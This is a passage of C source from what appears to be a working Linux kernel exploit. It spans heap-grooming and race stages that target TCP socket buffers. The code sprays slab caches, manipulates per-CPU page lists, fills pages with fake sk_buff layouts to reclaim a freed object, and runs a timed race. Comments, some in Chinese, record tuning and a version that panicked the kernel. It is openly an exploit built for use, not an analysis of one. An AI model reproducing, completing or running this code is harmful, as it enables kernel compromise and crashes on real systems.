		(void)pin_current_thread(g_stage_cleanup_cpu);
	if (stage->guards != NULL) {
		int *fds = malloc(FULL_GUARD_COUNT * 2U * sizeof(int));

		if (fds != NULL) {
			unsigned int n = 0;

			for (i = 0; i < FULL_GUARD_COUNT; i++) {
				fds[n++] = stage->guards[i].tx;
				fds[n++] = stage->guards[i].rx;
			}
			close_fds_parallel(fds, n);
			free(fds);
		} else {
			for (i = 0; i < FULL_GUARD_COUNT; i++) {
				if (stage->guards[i].tx >= 0)
					(void)close(stage->guards[i].tx);
				if (stage->guards[i].rx >= 0)
					(void)close(stage->guards[i].rx);
			}
		}
		for (i = 0; i < FULL_GUARD_COUNT; i++) {
			stage->guards[i].tx = -1;
			stage->guards[i].rx = -1;
		}
		free(stage->guards);
		stage->guards = NULL;
	}
	stage->pairs_made = 0;
}

static void diag_abandon_after_spray_miss(struct full_exploit_stage *stage)
{
	close_stage_guards(stage);
	/* victim_fd (and the held sockets inside result) stay open: closing a
	 * morphed victim with a dangling OOO tree would purge and panic. */
	stage->race.victim_fd = -1;
}

/* --------------------------------------------------- one cmsg-skb trigger */

/* Clean-fill design (hybrid sweep + per-attempt topup):
 *  - At the start of every Stage B/C slot, the full persistent flush pool
 *    is drained (if armed) and re-armed on q_cpu.  The large sweep
 *    consumes every free skbuff_fclone_cache object left by earlier
 *    slots/retained attempts before the first race of the slot, so the
 *    race's active slab is a fresh slab containing only our guard skbs.
 *  - Before every race attempt a small fresh batch of topup guards is
 *    armed on q_cpu (see flush_rearm_hook) to cover the single new
 *    partial slab produced by the previous failed attempt, ending with a
 *    topup-only active slab for that attempt.  On success/abandon only the
 *    armed topup guards are drained; the large pool stays live until the
 *    next slot sweep.
 *  - The per-attempt batch is cheap (~256 allocations), while the
 *    expensive full sweep runs once per slot instead of once per attempt.
 */
static struct full_exploit_stage *g_flush_stage;
static int g_flush_qcpu;
static struct full_socket_pair *g_flush_pool;
static unsigned int g_flush_pool_count;
static unsigned int g_flush_wanted = FULL_FLUSH_GUARD_COUNT;
static unsigned int g_flush_armed;
static unsigned int g_flush_live_start;

/* When a Stage B/C root misses the kmalloc-512 spray, the target fclone
 * slab still contains live OOO skbs (often from retained sockets in the
 * global skbuff_fclone_cache partial lists).  Grow the clean-fill guard
 * pool on the next slot so the race is pushed past all partial slabs into
 * a fresh slab. */
static void bump_flush_pool(void)
{
	unsigned int next = g_flush_wanted * 2U;

	if (next > FULL_FLUSH_GUARD_MAX)
		next = FULL_FLUSH_GUARD_MAX;
	if (next != g_flush_wanted) {
		g_flush_wanted = next;
		fprintf(stderr, "FLUSH_POOL_BUMP wanted=%u\n", g_flush_wanted);
	}
}
#define FLUSH_POOL_CHUNK 8192U

static int ensure_flush_pool(unsigned int wanted, int avoid_cpu)
{
	struct full_socket_pair *grown;
	unsigned int i;

	if (g_flush_pool_count >= wanted)
		return 0;
	grown = realloc(g_flush_pool, wanted * sizeof(*grown));
	if (grown == NULL)
		return ENOMEM;
	g_flush_pool = grown;
	for (i = g_flush_pool_count; i < wanted; i++) {
		g_flush_pool[i].tx = -1;
		g_flush_pool[i].rx = -1;
	}
	/* A single listener port is limited by the ephemeral source-port range
	 * (~16k connections); use a new loopback listener per chunk so larger
	 * adaptive guard pools (up to FULL_FLUSH_GUARD_MAX) still establish. */
	while (g_flush_pool_count < wanted) {
		unsigned int end = g_flush_pool_count + FLUSH_POOL_CHUNK;
		int err;

		if (end > wanted)
			end = wanted;
		err = full_establish_pairs_parallel(
			&g_flush_pool[g_flush_pool_count],
			end - g_flush_pool_count, avoid_cpu);
		if (err != 0)
			return err;
		g_flush_pool_count = end;
	}
	return 0;
}

/* Drain any previously armed flush guards and re-arm the full pool on
 * q_cpu, consuming all free fclone partial slabs left since the last
 * sweep.  Called once at the start of each Stage B/C slot. */
static int full_flush_sweep(void)
{
	int error_number;
	uint64_t t0 = monotonic_ns();

	if (g_flush_pool == NULL || g_flush_pool_count == 0)
		return EINVAL;
	if (g_flush_armed > 0) {
		/* Drain the live remainder of the previous flush pool on
		 * q_cpu so its freed fclone/head slab pages are consumed by
		 * the re-arm below rather than flooding a different CPU's
		 * PCP list. */
		error_number = full_drain_guards(g_flush_pool,
						 g_flush_live_start,
						 g_flush_armed);
		if (error_number != 0)
			return error_number;
		g_flush_armed = 0;
		g_flush_live_start = 0;
	}
	error_number = full_arm_guards(g_flush_pool, 0U, g_flush_pool_count);
	if (error_number != 0)
		return error_number;
	g_flush_armed = g_flush_pool_count;
	g_flush_live_start = 0;
	fprintf(stderr, "FLUSH_SWEEP armed=%u us=%llu\n", g_flush_armed,
		(unsigned long long)((monotonic_ns() - t0) / 1000U));
	return 0;
}

/*
 * Fast per-attempt clean-fill:
 *  - The large flush pool (16384 guards) is armed ONCE on q_cpu and kept
 *    live for the whole process; it consumes pre-existing free fclone
 *    objects and never needs to be drained/re-armed per attempt.
 *  - Before every race attempt a small batch of fresh guard sockets
 *    (FLUSH_TOPUP_PER_ATTEMPT) is armed on q_cpu.  These allocations fill
 *    the current active slab (which may still hold live skbs retained by
 *    previous failed attempts) and leave a fresh slab containing only the
 *    topup guards for the race.  On success/abandon only the armed topup
 *    guards are drained, so the stale slab can be discarded and the
 *    initial large pool is reused by later attempts/stages without a
 *    ~0.6s drain+16384-send cycle per attempt.
 */
#define FLUSH_TOPUP_PER_ATTEMPT 256U
/* Number of clean-fill probe guards armed on q_cpu during the q_lane probe
 * window.  All but the final 32 stay live to waste through any leftover
 * partial slabs and pin physical order-2 buddies; draining only the final
 * 32 opens slots in the last (fresh) slab, so Q's data skbs land in a
 * slab that contains no held probe guards.  The post-gate guards then fill
 * the remaining free slots of that slab, capturing the freed stale skb2
 * slot.  q_cpu's slab is intentionally left unfilled after Q's sends (no
 * qtail hook): if it were full and unfrozen when the old send path frees
 * the stale skb2 on old_cpu, the slab would be parked on old_cpu's
 * cpu_partial list and be unreachable from q_cpu. */
#define FLUSH_SLOT_PROBE 512U
#define FLUSH_SLOT_PROBE_DROP 32U
#define FLUSH_SLOT_PROBE_HOLD (FLUSH_SLOT_PROBE - FLUSH_SLOT_PROBE_DROP)
#define FLUSH_SLOT_BASE FLUSH_TOPUP_PER_ATTEMPT
#define FLUSH_SLOT_DROP_START (FLUSH_SLOT_BASE + FLUSH_SLOT_PROBE_HOLD)
#define FLUSH_SLOT_END (FLUSH_SLOT_BASE + FLUSH_SLOT_PROBE)
/* Forward-drained post-gate guard prefix: five order-2 fclone slabs'
 * worth (5 x 32).  The first slab is the one captured by the earliest
 * post-gate guards (the stale slot's slab); freeing five slabs forward
 * empties it and pushes it through the cpu_partial drain to buddy/PCP
 * while it is still within a handful of pages of the PCP head. */
#define POST_GUARD_EVICT_PAIRS 160U
/* Early decoy-B slice allocated on old_cpu right after root to sweep any
 * slab parked on old_cpu's per-CPU partial list by the cross-CPU
 * child-purge free. */
#define DECOY_EARLY_OLD_PAIRS 1024U
#define FLUSH_TOPUP_CHUNK 1024U
#define FLUSH_TOPUP_MAX 8192U
static struct full_socket_pair *g_topup_pool;
static unsigned int g_topup_pool_count;
static unsigned int g_topup_armed;
static unsigned int g_qslot_held;
static unsigned int g_qslot_armed_end;

static int ensure_topup_pool(unsigned int wanted, int avoid_cpu)
{
	struct full_socket_pair *grown;
	unsigned int target;
	unsigned int i;

	if (wanted > FLUSH_TOPUP_MAX)
		return ENOSPC;
	if (g_topup_pool_count >= wanted)
		return 0;
	target = ((wanted + FLUSH_TOPUP_CHUNK - 1U) / FLUSH_TOPUP_CHUNK) *
		 FLUSH_TOPUP_CHUNK;
	if (target > FLUSH_TOPUP_MAX)
		target = FLUSH_TOPUP_MAX;
	if (target <= g_topup_pool_count)
		return 0;
	grown = realloc(g_topup_pool, target * sizeof(*grown));
	if (grown == NULL)
		return ENOMEM;
	g_topup_pool = grown;
	for (i = g_topup_pool_count; i < target; i++) {
		g_topup_pool[i].tx = -1;
		g_topup_pool[i].rx = -1;
	}
	while (g_topup_pool_count < target) {
		unsigned int chunk = target - g_topup_pool_count;
		int err;

		if (chunk > FLUSH_TOPUP_CHUNK)
			chunk = FLUSH_TOPUP_CHUNK;
		err = full_establish_pairs_parallel(
			&g_topup_pool[g_topup_pool_count], chunk, avoid_cpu);
		if (err != 0)
			return err;
		g_topup_pool_count += chunk;
	}
	return 0;
}

static int full_drain_qslot_held(void);

static int full_drain_topup_guards(void)
{
	int error_number;

	error_number = full_drain_qslot_held();
	if (error_number != 0)
		return error_number;
	if (g_topup_armed == 0)
		return 0;
	error_number = full_wait_guards_held(g_topup_pool, 0U,
					     g_topup_armed);
	if (error_number != 0)
		return error_number;
	error_number = full_drain_guards(g_topup_pool, 0U, g_topup_armed);
	if (error_number != 0)
		return error_number;
	g_topup_armed = 0;
	return 0;
}

static int qslot_probe_hook(void)
{
	unsigned int i;
	uint64_t hook_start = monotonic_ns();
	int error_number;

	/* distinct_qslot_timed_probe may invoke this hook more than once
	 * for the same attempt (when the old thread re-arms its storm
	 * expiry).  Drain whatever a previous call left armed first; an
	 * unconditional re-arm leaves two bytes in the held guards and the
	 * queued==1 wait then times out for 5 s on every later attempt. */
	error_number = full_drain_qslot_held();
	if (error_number != 0)
		return error_number;
	for (i = FLUSH_SLOT_BASE; i < FLUSH_SLOT_END; i++) {
		unsigned char byte = (unsigned char)i;

		/* 2.01: 同 full_arm_guards，先给 rx 打 TCP_QUICKACK 再发。 */
		(void)set_integer_option(g_topup_pool[i].rx, IPPROTO_TCP,
					 TCP_QUICKACK, 1);
		error_number = send_once(g_topup_pool[i].tx, &byte,
					 sizeof(byte));
		if (error_number != 0) {
			__atomic_store_n(&g_qslot_armed_end, i,
					 __ATOMIC_RELEASE);
			__atomic_store_n(&g_qslot_arm_ns,
					 monotonic_ns() - hook_start,
					 __ATOMIC_RELEASE);
			return error_number;
		}
	}
	__atomic_store_n(&g_qslot_armed_end, FLUSH_SLOT_END,
			 __ATOMIC_RELEASE);
	error_number = full_wait_guards_held(g_topup_pool, FLUSH_SLOT_BASE,
					     FLUSH_SLOT_END);
	__atomic_store_n(&g_qslot_arm_ns, monotonic_ns() - hook_start,
			 __ATOMIC_RELEASE);
	if (error_number != 0)
		return error_number;
	/* Keep all 512 probe guards live here.  The final 32 are drained by
	 * qslot_release_hook on this same q_lane sender thread right after
	 * lane->go (i.e., after the storm has paused old_cpu and the morph
	 * completed), so the active slab's free slots are exposed only for
	 * the drain and Q's immediate connect/send, and a late storm re-arm
	 * can no longer leave them open across the remaining wait. */
	__atomic_store_n(&g_qslot_held, 0, __ATOMIC_RELEASE);
	return 0;
}

static int qslot_release_hook(void)
{
	uint64_t t0 = monotonic_ns();
	int error_number;

	if (__atomic_load_n(&g_qslot_held, __ATOMIC_ACQUIRE) != 0)
		return 0;
	if (__atomic_load_n(&g_qslot_armed_end, __ATOMIC_ACQUIRE) <
	    FLUSH_SLOT_DROP_START)
		return 0;
	/* Open slots only in the active (last-allocated) slab by draining
	 * the final 32 probe guards.  The earlier 480 guards stay live so
	 * every other fresh probe slab remains allocated; the active slab
	 * therefore has a live physical buddy blocker and cannot coalesce
	 * into a higher-order free block when it is later freed. */
	error_number = full_drain_guards_reverse(g_topup_pool,
						 FLUSH_SLOT_DROP_START,
						 FLUSH_SLOT_END);
	if (error_number != 0)
		return error_number;
	__atomic_store_n(&g_qslot_armed_end, FLUSH_SLOT_DROP_START,
			 __ATOMIC_RELEASE);
	__atomic_store_n(&g_qslot_held, FLUSH_SLOT_PROBE_HOLD,
			 __ATOMIC_RELEASE);
	{
		uint64_t drain_ns = monotonic_ns() - t0;
		uint64_t target_ns = __atomic_load_n(&g_qslot_target_ns,
						     __ATOMIC_ACQUIRE);

		__atomic_store_n(&g_qslot_drain_ns, drain_ns,
				 __ATOMIC_RELAXED);
		if (target_ns != 0)
			fprintf(stderr,
				"QSLOT_RELEASE dur_us=%llu to_target_us=%lld cpu=%d\n",
				(unsigned long long)(drain_ns / 1000U),
				(long long)((int64_t)monotonic_ns() -
					    (int64_t)target_ns) / 1000,
				sched_getcpu());
		else
			fprintf(stderr,
				"QSLOT_RELEASE dur_us=%llu to_target_us=na cpu=%d\n",
				(unsigned long long)(drain_ns / 1000U),
				sched_getcpu());
	}
	return 0;
}

static int full_drain_qslot_held(void)
{
	unsigned int end = __atomic_load_n(&g_qslot_armed_end,
					   __ATOMIC_ACQUIRE);
	unsigned int held = __atomic_load_n(&g_qslot_held,
					    __ATOMIC_ACQUIRE);
	int error_number;

	if (end == 0 && held == 0)
		return 0;
	if (end < FLUSH_SLOT_BASE)
		end = FLUSH_SLOT_BASE;
	if (end > FLUSH_SLOT_END)
		end = FLUSH_SLOT_END;
	if (end > FLUSH_SLOT_BASE) {
		error_number = full_drain_guards(g_topup_pool,
						 FLUSH_SLOT_BASE, end);
		if (error_number != 0)
			return error_number;
	}
	__atomic_store_n(&g_qslot_armed_end, 0, __ATOMIC_RELEASE);
	__atomic_store_n(&g_qslot_held, 0, __ATOMIC_RELEASE);
	return 0;
}

static void flush_rearm_hook(void)
{
	struct full_exploit_stage *stage = g_flush_stage;
	int return_cpu = sched_getcpu();
	int error_number;

	if (stage == NULL || stage->flush_guards == NULL)
		return;
	error_number = pin_current_thread(g_flush_qcpu);
	if (error_number != 0)
		distinct_quarantine("flush guard pin failed", false);
	if (__atomic_load_n(&g_qslot_held, __ATOMIC_ACQUIRE) != 0) {
		error_number = full_drain_qslot_held();
		if (error_number != 0)
			distinct_quarantine("qslot held guard drain failed",
					    false);
	}
	/* Drain the previous attempt's topup batch before arming the next
	 * one.  Keeping 256 guards per failed attempt armed until root would
	 * accumulate thousands of guard skbs; draining them at root then
	 * frees hundreds of order-2/order-3 slab pages at once and can push
	 * q_cpu's PCP past its high watermark, bulk-draining the stale
	 * fclone page to buddy before the primary kmalloc-512 spray. */
	if (g_topup_armed != 0) {
		error_number = full_drain_topup_guards();
		if (error_number != 0)
			distinct_quarantine("flush topup guard drain failed",
					    false);
		stage->flush_armed = false;
	}
	/* Create any needed topup sockets before arming the clean-fill
	 * guards so their handshake churn is swept by the guard arm. */
	error_number = ensure_topup_pool(FLUSH_SLOT_END, g_flush_qcpu);
	if (error_number != 0)
		distinct_quarantine("flush topup pool allocation failed",
				    false);
	error_number = full_arm_guards(g_topup_pool, 0U,
				       FLUSH_TOPUP_PER_ATTEMPT);
	if (error_number != 0)
		distinct_quarantine("flush topup guard arm failed", false);
	g_topup_armed = FLUSH_TOPUP_PER_ATTEMPT;
	stage->flush_armed = true;
	if (return_cpu >= 0) {
		error_number = pin_current_thread(return_cpu);
		if (error_number != 0)
			distinct_quarantine("flush guard restore pin failed", false);
	}
}

/* Fault anonymous pages on q_cpu immediately before the reverse post-gate
 * drain so the per-CPU page list has ample headroom: faulting this many
 * pages consumes q_cpu's order-0 PCP pages and lowers pcp->count toward
 * zero, so the ~40 order-2/order-3 fclone slab pages freed by the final
 * drain stay on q_cpu's PCP list instead of being bulk-drained to buddy
 * and coalesced before the primary kmalloc-512 spray runs.  Kept resident
 * through the purge (released via MADV_DONTNEED afterwards) and refaulted
 * on the next root. */
/* 1.94: 逐页摸（每页一个 page fault，~1.5us/页）在 64MB 上是 ~25ms，
 * 而这两处只是要「在 q_cpu 上把页 fault 出来」（populate）就完事。
 * MADV_POPULATE_WRITE (23, Linux 5.14+) 让内核在 madvise 里连续 fault，
 * 页面还是走调用 CPU 的 PCP 拿 MOVABLE order-0 页，语义一样，少了一万
 * 多次用户态陷阱。不支持/被挡时回退到原来的逐页写。 */
#ifndef MADV_POPULATE_WRITE
#define MADV_POPULATE_WRITE 23
#endif
static void populate_write_all(unsigned char *buf, size_t len)
{
	size_t i;

	if (buf == NULL || len == 0)
		return;
	if (madvise(buf, len, MADV_POPULATE_WRITE) == 0)
		return;
	for (i = 0; i < len; i += 4096U)
		buf[i] = 1;
}

static unsigned char *g_pcp_prep_buf;
static size_t g_pcp_prep_len;

static void pcp_prep_qcpu(void)
{
	const char *e = getenv("PCP_PREP_MB");
	/* 2.03 回退 2.02 的 32MB（内核 panic），回到 2.01 的 64MB。 */
	unsigned long mb = 64UL;
	size_t len;
	size_t i;
	void *m;

	if (e != NULL && e[0] != '\0') {
		unsigned long v = strtoul(e, NULL, 0);

		if (v == 0UL) {
			if (g_pcp_prep_buf != NULL &&
			    g_pcp_prep_len != 0)
				(void)madvise(g_pcp_prep_buf,
					      g_pcp_prep_len,
					      MADV_DONTNEED);
			return;
		}
		if (v <= 512UL)
			mb = v;
	}
	len = (size_t)mb << 20;
	if (g_pcp_prep_buf == NULL || g_pcp_prep_len != len) {
		if (g_pcp_prep_buf != NULL) {
			(void)madvise(g_pcp_prep_buf, g_pcp_prep_len,
				      MADV_DONTNEED);
			(void)munmap(g_pcp_prep_buf, g_pcp_prep_len);
			g_pcp_prep_buf = NULL;
			g_pcp_prep_len = 0;
		}
		m = mmap(NULL, len, PROT_READ | PROT_WRITE,
			 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (m == MAP_FAILED)
			return;
		g_pcp_prep_buf = m;
		g_pcp_prep_len = len;
	} else {
		(void)madvise(g_pcp_prep_buf, g_pcp_prep_len,
		      MADV_DONTNEED);
	}
	populate_write_all((unsigned char *)g_pcp_prep_buf, len);
}

static void pcp_release_qcpu(void)
{
	if (g_pcp_prep_buf != NULL && g_pcp_prep_len != 0)
		(void)madvise(g_pcp_prep_buf, g_pcp_prep_len,
			      MADV_DONTNEED);
}

/* Optional free_count priming: fault an anonymous buffer before the race,
 * then MADV_DONTNEED it on q_cpu after pcp_prep to raise pcp->free_count to
 * the cap.  A single synchronous order-2 free (closing a 1 MiB pipe ring)
 * then sets PCPF_PREV_FREE_HIGH_ORDER without hitting the threshold; the
 * next order-2 free (the stale fclone slab page) triggers free_high and
 * drains that slab page's PCP list round-robin to buddy. */
static unsigned char *g_prime_buf[2];
static size_t g_prime_len[2];
static int g_prime_pipe_rd[2] = { -1, -1 };
static int g_prime_pipe_wr[2] = { -1, -1 };

static size_t env_mb(const char *name, unsigned long def_mb,
		     unsigned long max_mb)
{
	const char *e = getenv(name);
	unsigned long mb = def_mb;

	if (e != NULL && e[0] != '\0') {
		unsigned long v = strtoul(e, NULL, 0);

		if (v == 0UL)
			return 0;
		if (v <= max_mb)
			mb = v;
	}
	return (size_t)mb << 20;
}

static void pcp_prime_prepare_idx(int idx)
{
	size_t len = env_mb("PRIME_PCP_MB", 16UL, 128UL);
	size_t i;

	if (len == 0)
		return;
	if (g_prime_buf[idx] == NULL || g_prime_len[idx] != len) {
		if (g_prime_buf[idx] != NULL) {
			(void)madvise(g_prime_buf[idx], g_prime_len[idx],
				      MADV_DONTNEED);
			(void)munmap(g_prime_buf[idx], g_prime_len[idx]);
			g_prime_buf[idx] = NULL;
			g_prime_len[idx] = 0;
		}
		g_prime_buf[idx] = mmap(NULL, len, PROT_READ | PROT_WRITE,
					MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (g_prime_buf[idx] == MAP_FAILED) {
			g_prime_buf[idx] = NULL;
			return;
		}
		g_prime_len[idx] = len;
	} else {
		(void)madvise(g_prime_buf[idx], g_prime_len[idx],
			      MADV_DONTNEED);
	}
	/* 1.94: 原来是 16MB 的逐页 fault（4096 页 = 4096 次 page fault），
	 * 每个 stage 两处（PRIME_PCP_MB 默认 16MB × 2）→ 十几毫秒纯 fault。
	 * MADV_POPULATE_WRITE 让内核一次连续 fault（失败自动回退逐页写）。 */
	populate_write_all(g_prime_buf[idx], len);
	if (g_prime_pipe_rd[idx] < 0) {
		int pfd[2];
		int sz = 1 << 20;

		if (pipe2(pfd, O_CLOEXEC) == 0) {
			int rc, got = -1, fe = 0;

			g_prime_pipe_rd[idx] = pfd[0];
			g_prime_pipe_wr[idx] = pfd[1];
			rc = fcntl(g_prime_pipe_rd[idx], F_SETPIPE_SZ, sz);
			if (rc < 0)
				fe = errno;
			got = fcntl(g_prime_pipe_rd[idx], F_GETPIPE_SZ);
			fprintf(stderr,
				"PRIME%d_PIPE rc=%d errno=%d got=%d\n",
				idx + 1, rc, fe, got);
		}
	}
	fprintf(stderr, "PRIME%d_PREPARED mb=%zu pipe=%d\n",
		idx + 1, (size_t)(len >> 20), g_prime_pipe_rd[idx]);
}

static void pcp_prime_fire_idx(int idx)
{
	if (g_prime_buf[idx] == NULL || g_prime_len[idx] == 0)
		return;
	(void)madvise(g_prime_buf[idx], g_prime_len[idx], MADV_DONTNEED);
	if (g_prime_pipe_rd[idx] >= 0) {
		(void)close(g_prime_pipe_rd[idx]);
		g_prime_pipe_rd[idx] = -1;
	}
	if (g_prime_pipe_wr[idx] >= 0) {
		(void)close(g_prime_pipe_wr[idx]);
		g_prime_pipe_wr[idx] = -1;
	}
	fprintf(stderr, "PRIME%d_FIRED mb=%zu\n",
		idx + 1, (size_t)(g_prime_len[idx] >> 20));
}

static void pcp_prime_prepare(void)
{
	pcp_prime_prepare_idx(0);
	pcp_prime_prepare_idx(1);
}

static void pcp_prime_fire(void)
{
	pcp_prime_fire_idx(0);
}

/* Optional fake-pattern anonymous page spray: after the stale fclone slab
 * page is drained to buddy (MOVABLE or UNMOVABLE), fault order-0 MOVABLE
 * pages on q_cpu and fill every 4 KiB page with the fake sk_buff2 layout at
 * all eight 512-byte slot offsets. */
static unsigned char *g_anon_fake_buf;
static size_t g_anon_fake_len;

static void anon_fake_prepare(void)
{
	/* 2.0: 64 → 48MB（这个页级 fake 喷是 kmalloc-512 txopt 主喷之外的
	 * 第二条回收路线，实测 64MB 要 ~20ms/阶段。留 3/4 够用，
	 * ANON_FAKE_MB 可覆盖回 64。） */
	/* 2.03 回退 2.02 的 16MB（内核 panic），回到 2.01 的 32MB。 */
	size_t len = env_mb("ANON_FAKE_MB", 32UL, 512UL);

	if (len == 0)
		return;
	if (g_anon_fake_buf == NULL || g_anon_fake_len != len) {
		if (g_anon_fake_buf != NULL) {
			(void)madvise(g_anon_fake_buf, g_anon_fake_len,
				      MADV_DONTNEED);
			(void)munmap(g_anon_fake_buf, g_anon_fake_len);
			g_anon_fake_buf = NULL;
			g_anon_fake_len = 0;
		}
		g_anon_fake_buf = mmap(NULL, len, PROT_READ | PROT_WRITE,
				       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (g_anon_fake_buf == MAP_FAILED) {
			g_anon_fake_buf = NULL;
			return;
		}
		g_anon_fake_len = len;
	} else {
		(void)madvise(g_anon_fake_buf, g_anon_fake_len,
			      MADV_DONTNEED);
	}
	fprintf(stderr, "ANON_FAKE_PREPARED mb=%zu\n",
		(size_t)(len >> 20));
}

static void anon_fake_spray(void)
{
	unsigned char tmpl[4096];
	size_t fake_off, ref_off, skb_size, i;
	unsigned int k;

	if (g_anon_fake_buf == NULL || g_anon_fake_len == 0)
		return;
	if (g_prof.txopt_size == 0U ||
	    g_prof.fclones_skb2_off < g_prof.txopt_size ||
	    g_prof.fclones_ref_off <= g_prof.fclones_skb2_off) {
		fprintf(stderr, "ANON_FAKE_BAD_PROFILE\n");
		return;
	}
	fake_off = (size_t)g_prof.fclones_skb2_off - g_prof.txopt_size;
	ref_off = (size_t)g_prof.fclones_ref_off - g_prof.txopt_size;
	skb_size = (size_t)(g_prof.fclones_ref_off - g_prof.fclones_skb2_off);
	if (fake_off + skb_size > SPRAY_OPT_LEN || ref_off + 4U > SPRAY_OPT_LEN ||
	    skb_size + 4U > 0x200U) {
		fprintf(stderr, "ANON_FAKE_BAD_OFFSETS\n");
		return;
	}
	memset(tmpl, 0, sizeof(tmpl));
	for (k = 0; k < 8U; k++) {
		size_t root = skb_size + (size_t)k * 0x200U;

		memcpy(tmpl + root, spray_ctl + fake_off, skb_size);
		memcpy(tmpl + root + skb_size, spray_ctl + ref_off, 4U);
	}
	/* 1.94: 先一次性 populate（madvise 快速 fault，省掉 1.6 万次 page fault），
	 * 再只写每页里真正用得上的 8 个槽（0xf8+k*0x200，各 0xf8+4=252 字节）。
	 * 原来每页整页 memcpy 4KiB → 64MB 写量；现在 2016 字节/页，写量少一半。
	 * 页里其余字节是 DONTNEED 之后的零页，和模板里的 0 完全一致。 */
	populate_write_all(g_anon_fake_buf, g_anon_fake_len);
	for (i = 0; i < g_anon_fake_len; i += 4096U) {
		unsigned char *pg = g_anon_fake_buf + i;

		for (k = 0; k < 8U; k++) {
			size_t root = skb_size + (size_t)k * 0x200U;

			memcpy(pg + root, tmpl + root, skb_size + 4U);
		}
	}
	fprintf(stderr, "ANON_FAKE_SPRAY mb=%zu\n",
		(size_t)(g_anon_fake_len >> 20));
}

static bool full_run_cmsg_stage(struct full_exploit_stage *stage,
				unsigned int port_slot,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
				struct predrain_ctx *predrain)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = { q_cpu, v_cpu, morph_cpu, old_cpu };
	struct slabinfo_stat fclone_pre, fclone_post, k512_pre, k512_post;
	bool have_fclone_pre = false, have_fclone_post = false;
	bool have_k512_pre = false;
	unsigned int i;
	unsigned int decoy_early_end = 0;
	int error_number;

	memset(&fclone_pre, 0, sizeof(fclone_pre));
	memset(&fclone_post, 0, sizeof(fclone_post));
	memset(&k512_pre, 0, sizeof(k512_pre));
	memset(&k512_post, 0, sizeof(k512_post));
	g_slab_gate_verdict = -1;
	full_init_exploit_stage(stage);
	g_stage_cleanup_cpu = full_pick_cleanup_cpu(old_cpu, morph_cpu,
						    v_cpu, q_cpu);
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	{
		const char *ge = getenv("GATE_ATTEMPTS");
		unsigned long gv;

		if (ge && (gv = strtoul(ge, NULL, 0)) >= 1 &&
		    gv <= DISTINCT_MAX_ATTEMPTS)
			config.attempts = (unsigned int)gv;
	}
	config.port_offset = full_stage_port_offset(true, port_slot);
	stage->guards = calloc(FULL_GUARD_COUNT, sizeof(*stage->guards));
	if (stage->guards == NULL)
		distinct_quarantine("guard descriptor allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		stage->guards[i].tx = -1;
		stage->guards[i].rx = -1;
	}
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("guard CPU migration failed", false);
	error_number = full_establish_pairs_parallel(stage->guards,
						     FULL_GUARD_COUNT, q_cpu);
	if (error_number != 0)
		distinct_quarantine("guard pair allocation failed", false);
	stage->pairs_made = FULL_GUARD_COUNT;
	error_number = ensure_flush_pool(g_flush_wanted, q_cpu);
	if (error_number != 0)
		distinct_quarantine("flush guard pool allocation failed", false);
	stage->flush_guards = g_flush_pool;
	stage->flush_made = g_flush_pool_count;
	stage->flush_armed = false;
	error_number = full_arm_guards(stage->guards, 0U, FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q prime-guard arm failed", false);
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard + FULL_RECLAIM_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			distinct_quarantine("reserved guard-arm CPU migration failed", false);
		error_number = full_arm_guards(stage->guards, first_guard, end_guard);
		if (error_number != 0)
			distinct_quarantine("reserved guard arm failed", false);
	}
	stage->pre_armed = true;
	error_number = predrain_topup_persistent(predrain, reclaim_cpus,
						 FULL_RECLAIM_CPU_COUNT);
	if (error_number != 0) {
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		return false;
	}
	/* Acquire the reusable idle decoy pool before the race (never
	 * between root and close(q_fd)); reused across non-root slots. */
	if (decoy_enabled()) {
		char decoy_tag[48];

		snprintf(decoy_tag, sizeof(decoy_tag),
			 "stage=BC slot=%u", port_slot);
		if (decoy_reuse_acquire(&stage->decoys, filter, old_cpu,
					morph_cpu, v_cpu, q_cpu,
					decoy_tag) == 0) {
			full_cleanup_safe_final_gate_miss(stage, old_cpu,
							  morph_cpu, v_cpu,
							  q_cpu, false);
			return false;
		}
	}
	/* Sweep accumulated fclone partial slabs on q_cpu once per slot and
	 * leave the full flush pool armed; flush_rearm_hook then only arms a
	 * small topup batch per race attempt. */
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("flush sweep CPU migration failed", false);
	{
		const char *pde = getenv("POOL_DONOR");
		unsigned int pool_donor = 1024U;

		if (pde != NULL && pde[0] != '\0') {
			unsigned long pv = strtoul(pde, NULL, 0);

			if (pv >= 64UL && pv <= FULL_FLUSH_GUARD_MAX)
				pool_donor = (unsigned int)pv;
			else if (pv == 0UL)
				pool_donor = 0U;
		}
		error_number = full_flush_sweep();
		if (error_number != 0)
			distinct_quarantine("flush sweep failed", false);
		if (pool_donor > g_flush_pool_count)
			pool_donor = g_flush_pool_count;

		/* Arm window-hold decoys BEFORE the race so Q's retransmit timer
		 * cannot fire during the ~0.5 s arm and rewrite the victim's stale
		 * OOO rbtree before close(q_fd).  D/L fclone allocations stay on
		 * non-q_cpu CPUs before the race has created any stale slot. */
		if (stage->decoys.count != 0) {
			uint64_t arm_l_t0 = monotonic_ns();
			unsigned int ds = decoy_arm_l(&stage->decoys, q_cpu);

			fprintf(stderr, "DECOY_ARM_L stage=BC slot=%u sent=%u us=%llu\n",
				port_slot, ds,
				(unsigned long long)((monotonic_ns() - arm_l_t0) / 1000U));
			if (ds != stage->decoys.count) {
				decoy_discard(&stage->decoys);
